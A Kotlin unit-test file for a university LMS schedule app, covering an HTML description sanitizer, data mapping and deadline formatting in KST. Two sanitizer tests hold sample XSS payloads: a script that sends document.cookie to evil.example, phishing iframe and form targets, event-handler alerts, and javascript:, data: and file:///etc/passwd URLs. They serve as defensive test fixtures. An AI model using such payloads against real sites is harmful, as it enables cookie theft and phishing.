package kr.ac.ssu.learningschedule.feature.learning

import io.github.chlwhdtn03.LmsSubjectsResult
import io.github.chlwhdtn03.data.Lms.Subject as ApiSubject
import io.github.chlwhdtn03.data.Lms.TodoList
import java.time.Instant
import java.util.TimeZone
import kr.ac.ssu.learningschedule.core.integration.lms.LmsGateway
import kr.ac.ssu.learningschedule.feature.learning.data.mapper.LearningMapper
import kr.ac.ssu.learningschedule.feature.learning.data.remote.LearningDeadlines
import kr.ac.ssu.learningschedule.feature.learning.data.remote.LmsLearningRemoteDataSource
import kr.ac.ssu.learningschedule.feature.learning.data.remote.RemoteLearningCourse
import kr.ac.ssu.learningschedule.feature.learning.data.remote.RemoteLearningItem
import kr.ac.ssu.learningschedule.feature.learning.domain.repository.LearningDeadlineCandidates
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.DescriptionBlock
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.DescriptionInline
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.DetailDeadlineBadge
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.formatDetailCompactKst
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.formatDetailDateKst
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.formatDetailFullHmKst
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.formatDetailTimeKst
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.formatPointsPossible
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.resolveDetailDeadlineBadge
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.resolveLearningPeriodInfo
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.sanitizeExternalDescriptionUrl
import kr.ac.ssu.learningschedule.feature.learning.presentation.detail.sanitizeLearningDescription
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class LearningDescriptionSanitizerTest {

    @Test
    fun parsesParagraphsHeadingsNestedListsFormattingAndSafeLinks() {
        val html = """
            <p>제출할 요구사항에 기반하여<br/>아키텍처를 설계하시오.</p>
            <h3>제출 항목</h3>
            <ul>
                <li><strong>모듈별</strong> 아키텍처</li>
                <li>기술 스택 정의 및 <em>할당뷰</em> 아키텍처
                    <ul>
                        <li>구현 기술: 프론트&middot;백&middot;DB 선택</li>
                        <li>운영 환경 및 <code>배치 구조</code> 정의</li>
                    </ul>
                </li>
            </ul>
            <ol>
                <li>첫 번째 단계</li>
                <li>두 번째 단계</li>
            </ol>
            <hr/>
            <blockquote>참고: <a href="https://canvas.ssu.ac.kr/courses/10">LMS 참고 문서</a></blockquote>
        """.trimIndent()

        val result = sanitizeLearningDescription(html)
        assertFalse(result.isEmpty)
        assertFalse(result.hadUnsafeContentStripped)

        val blocks = result.blocks
        assertTrue(blocks[0] is DescriptionBlock.Paragraph)
        val p0 = blocks[0] as DescriptionBlock.Paragraph
        assertEquals(
            listOf(
                DescriptionInline.Text("제출할 요구사항에 기반하여"),
                DescriptionInline.LineBreak,
                DescriptionInline.Text("아키텍처를 설계하시오.")
            ),
            p0.inlines
        )

        val h3 = blocks[1] as DescriptionBlock.Heading
        assertEquals(3, h3.level)
        assertEquals(listOf(DescriptionInline.Text("제출 항목")), h3.inlines)

        val ul1 = blocks[2] as DescriptionBlock.ListItem
        assertFalse(ul1.ordered)
        assertEquals(0, ul1.depth)
        assertTrue((ul1.inlines[0] as DescriptionInline.Text).bold)

        val ul2 = blocks[3] as DescriptionBlock.ListItem
        assertEquals(0, ul2.depth)

        val nested1 = blocks[4] as DescriptionBlock.ListItem
        assertEquals(1, nested1.depth)
        assertEquals(
            listOf(DescriptionInline.Text("구현 기술: 프론트·백·DB 선택")),
            nested1.inlines
        )

        val nested2 = blocks[5] as DescriptionBlock.ListItem
        assertEquals(1, nested2.depth)
        assertTrue(nested2.inlines.any { it is DescriptionInline.Text && it.code && it.text == "배치 구조" })

        val ol1 = blocks[6] as DescriptionBlock.ListItem
        assertTrue(ol1.ordered)
        assertEquals(1, ol1.index)

        val ol2 = blocks[7] as DescriptionBlock.ListItem
        assertTrue(ol2.ordered)
        assertEquals(2, ol2.index)

        assertEquals(DescriptionBlock.Divider, blocks[8])

        val quote = blocks[9] as DescriptionBlock.Quote
        val link = quote.inlines.filterIsInstance<DescriptionInline.Link>().single()
        assertEquals("LMS 참고 문서", link.text)
        assertEquals("https://canvas.ssu.ac.kr/courses/10", link.url)
    }

    @Test
    fun stripsScriptsStylesIframesFormsAndEventHandlersCompletely() {
        val malicious = """
            <p onclick="alert(1)">안전한 본문</p>
            <script type="text/javascript">window.location='https://evil.example/?c='+document.cookie</script>
            <style>body { display: none; }</style>
            <iframe src="https://evil.example/phish">iframe body</iframe>
            <object data="evil.swf">object body</object>
            <embed src="evil.swf"/>
            <form action="https://evil.example"><input type="password"/></form>
            <svg><script>alert(2)</script></svg>
            <img src="x" onerror="alert(3)"/>
            <p>이후 문단</p>
        """.trimIndent()

        val result = sanitizeLearningDescription(malicious)
        assertTrue(result.hadUnsafeContentStripped)
        val renderedText = result.blocks.joinToString("\n") { block ->
            when (block) {
                is DescriptionBlock.Paragraph -> block.inlines.joinToString("") { inlineText(it) }
                is DescriptionBlock.Heading -> block.inlines.joinToString("") { inlineText(it) }
                is DescriptionBlock.ListItem -> block.inlines.joinToString("") { inlineText(it) }
                is DescriptionBlock.Quote -> block.inlines.joinToString("") { inlineText(it) }
                DescriptionBlock.Divider -> ""
            }
        }
        assertTrue(renderedText.contains("안전한 본문"))
        assertTrue(renderedText.contains("이후 문단"))
        assertFalse(renderedText.contains("alert"))
        assertFalse(renderedText.contains("cookie"))
        assertFalse(renderedText.contains("display: none"))
        assertFalse(renderedText.contains("iframe body"))
        assertFalse(renderedText.contains("object body"))
    }

    @Test
    fun blocksUnsafeLinkSchemesAndPreservesPlainLabelWithoutLink() {
        val unsafeUrls = listOf(
            "javascript:alert(1)",
            "JAVASCRIPT:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "file:///etc/passwd",
            "intent://scan/#Intent;end",
            "http://insecure.example.com/page",
            "https://user:pass@example.com/secret",
            "https://example.com\\evil",
            "https://example.com/path with space",
            "https://example.com/\nnewline",
            "/relative/path",
            ""
        )
        for (url in unsafeUrls) {
            assertNull("Should reject unsafe URL: $url", sanitizeExternalDescriptionUrl(url))
        }
        assertEquals(
            "https://docs.example.org/guide?v=1",
            sanitizeExternalDescriptionUrl("  https://docs.example.org/guide?v=1  ")
        )

        val html = """<p><a href="javascript:alert(1)">위험한 링크</a>와 <a href="https://ssu.ac.kr/notice">안전한 링크</a></p>"""
        val result = sanitizeLearningDescription(html)
        assertTrue(result.hadUnsafeContentStripped)
        val paragraph = result.blocks.single() as DescriptionBlock.Paragraph
        val links = paragraph.inlines.filterIsInstance<DescriptionInline.Link>()
        assertEquals(1, links.size)
        assertEquals("https://ssu.ac.kr/notice", links.single().url)
        val fullText = paragraph.inlines.joinToString("") { inlineText(it) }
        assertTrue(fullText.contains("위험한 링크"))
    }

    @Test
    fun handlesNullEmptyBlankWhitespaceOnlyAndMalformedHtmlSafely() {
        assertTrue(sanitizeLearningDescription(null).isEmpty)
        assertTrue(sanitizeLearningDescription("").isEmpty)
        assertTrue(sanitizeLearningDescription("   \n\t  ").isEmpty)
        assertTrue(sanitizeLearningDescription("<p>   </p><div><br/></div>").isEmpty)
        assertTrue(sanitizeLearningDescription("<!-- only comment -->").isEmpty)
        assertTrue(sanitizeLearningDescription("<script>unclosed script").isEmpty)

        // Malformed / unclosed tags should not crash and should keep safe text
        val malformed = "<p>닫히지 않은 <b>강조 <i>텍스트<ul><li>항목 1<li>항목 2"
        val parsed = sanitizeLearningDescription(malformed)
        assertFalse(parsed.isEmpty)
        assertTrue(parsed.blocks.any { it is DescriptionBlock.ListItem })

        // Escaped HTML entities must stay literal text and never re-parse as script tags
        val escaped = "<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>"
        val escapedParsed = sanitizeLearningDescription(escaped)
        assertFalse(escapedParsed.hadUnsafeContentStripped)
        val p = escapedParsed.blocks.single() as DescriptionBlock.Paragraph
        assertEquals(listOf(DescriptionInline.Text("<script>alert(1)</script>")), p.inlines)
    }

    @Test
    fun preservesPlainTextNewlinesAndParagraphsWhenNoHtmlTagsPresent() {
        val plain = "첫 번째 줄\n두 번째 줄\n\n두 번째 문단"
        val result = sanitizeLearningDescription(plain)
        assertEquals(2, result.blocks.size)
        val first = result.blocks[0] as DescriptionBlock.Paragraph
        assertEquals(
            listOf(
                DescriptionInline.Text("첫 번째 줄"),
                DescriptionInline.LineBreak,
                DescriptionInline.Text("두 번째 줄")
            ),
            first.inlines
        )
        val second = result.blocks[1] as DescriptionBlock.Paragraph
        assertEquals(listOf(DescriptionInline.Text("두 번째 문단")), second.inlines)
    }

    @Test
    fun lmsTodoListDescriptionAndUnlockAtFlowThroughRemoteAndMapper() {
        val html = "<p>요구사항을 확인하세요.</p>"
        val apiSubject = ApiSubject(
            id = 101,
            termId = 20262,
            termName = "2026학년도 2학기",
            name = "소프트웨어공학",
            professor = "",
            totalStudents = 0,
            todoList = listOf(
                TodoList(
                    component_type = "assignment",
                    assignment_id = 55,
                    title = "과제 5. 아키텍처 설계",
                    due_date = "2026-11-15T14:59:00Z",
                    due_at = "2026-11-15T14:59:00Z",
                    late_at = "2026-11-21T14:59:00Z",
                    lock_at = "2026-11-21T14:59:00Z",
                    unlock_at = "2026-11-02T15:00:00Z",
                    description = html,
                    url = "https://canvas.ssu.ac.kr/courses/101/assignments/55"
                )
            ),
            attendances = emptyList(),
            discussions = emptyList(),
            submissions = emptyList(),
            scoredAssignments = emptyList(),
            permissionFailed = false
        )

        val remote = LmsLearningRemoteDataSource(NoOpGateway(), { true })
            .fromApi(LmsSubjectsResult(true, listOf(apiSubject)))
        val remoteItem = remote.courses.single().items.single()
        assertEquals(html, remoteItem.description)
        assertEquals("2026-11-02T15:00:00Z", remoteItem.deadlines.unlockAt)

        val mapped = LearningMapper.map(remote.courses)
        assertEquals(0, mapped.rejectedItems)
        val entry = mapped.entries.single()
        assertEquals(html, entry.description)
        assertEquals("2026-11-02T15:00:00Z", entry.deadlines.unlockAt)
        assertNull(entry.pointsPossible)
        assertNull(entry.submissionMethod)
    }

    @Test
    fun duplicateItemsWithConflictingDescriptionsAreMarkedRejected() {
        val deadlines = LearningDeadlines("2026-11-15T14:59:00Z", "2026-11-15T14:59:00Z", null, null, null)
        val a = RemoteLearningItem("assignment", 7, null, null, "과제 1", null, deadlines, description = "<p>A</p>")
        val b = RemoteLearningItem("assignment", 7, null, null, "과제 1", null, deadlines, description = "<p>B</p>")
        val mapped = LearningMapper.map(listOf(RemoteLearningCourse(10, 11, "과목", false, listOf(a, b))))
        assertEquals(1, mapped.entries.size)
        assertEquals(1, mapped.duplicateItems)
        assertEquals(1, mapped.rejectedItems)
    }

    @Test
    fun periodAndDeadlineBoundsStayDistinctAndFormatInKstRegardlessOfDeviceZone() {
        val original = TimeZone.getDefault()
        try {
            TimeZone.setDefault(TimeZone.getTimeZone("America/Los_Angeles"))
            val due = Instant.parse("2026-11-15T14:59:00Z") // 2026-11-15 23:59 KST
            val unlock = "2026-11-02T15:00:00Z" // 2026-11-03 00:00 KST
            val late = "2026-11-18T14:59:00Z" // 2026-11-18 23:59 KST
            val lock = "2026-11-21T14:59:00Z" // 2026-11-21 23:59 KST

            assertEquals("2026년 11월 15일", formatDetailDateKst(due))
            assertEquals("23:59 KST", formatDetailTimeKst(due))
            assertEquals("23:59:30 KST", formatDetailTimeKst(due.plusSeconds(30)))

            val period = resolveLearningPeriodInfo(
                dueAt = due,
                candidates = LearningDeadlineCandidates(
                    dueAt = due.toString(),
                    lateAt = late,
                    lockAt = lock,
                    unlockAt = unlock
                )
            )
            assertNotNull(period.unlockAt)
            assertNotNull(period.lateAt)
            assertNotNull(period.lockAt)
            assertEquals("11/03 00:00", formatDetailCompactKst(period.unlockAt!!))
            assertEquals("2026-11-18 23:59 KST", formatDetailFullHmKst(period.lateAt!!))
            assertEquals("11/21 23:59", formatDetailCompactKst(period.lockAt!!))

            // When lateAt equals dueAt, do not duplicate it as a separate late deadline.
            val sameLate = resolveLearningPeriodInfo(
                dueAt = due,
                candidates = LearningDeadlineCandidates(dueAt = due.toString(), lateAt = due.toString())
            )
            assertNull(sameLate.lateAt)

            // Badge boundaries
            assertEquals(DetailDeadlineBadge.OVERDUE, resolveDetailDeadlineBadge(due, due.plusSeconds(1)))
            assertEquals(DetailDeadlineBadge.IMMINENT, resolveDetailDeadlineBadge(due, due))
            assertEquals(DetailDeadlineBadge.IMMINENT, resolveDetailDeadlineBadge(due, due.minusSeconds(24 * 3600)))
            assertEquals(DetailDeadlineBadge.UPCOMING, resolveDetailDeadlineBadge(due, due.minusSeconds(24 * 3600 + 1)))
            assertEquals(DetailDeadlineBadge.UNKNOWN, resolveDetailDeadlineBadge(null, due))

            assertEquals("10점", formatPointsPossible(10.0))
            assertEquals("10.5점", formatPointsPossible(10.5))
        } finally {
            TimeZone.setDefault(original)
        }
    }

    private fun inlineText(inline: DescriptionInline): String = when (inline) {
        is DescriptionInline.Text -> inline.text
        is DescriptionInline.Link -> inline.text
        DescriptionInline.LineBreak -> "\n"
    }

    private class NoOpGateway : LmsGateway {
        override fun login(id: String, password: String, completion: (io.github.chlwhdtn03.LmsLoginResult) -> Unit) = Unit
        override fun logout(completion: (Boolean) -> Unit) = Unit
        override fun terms(completion: (io.github.chlwhdtn03.LmsTermsResult) -> Unit) = Unit
        override fun timetable(
            year: String,
            term: io.github.chlwhdtn03.data.Lms.Semester,
            isAuthorized: () -> Boolean,
            completion: (io.github.chlwhdtn03.LmsTimetableResult) -> Unit
        ) = Unit
    }
}
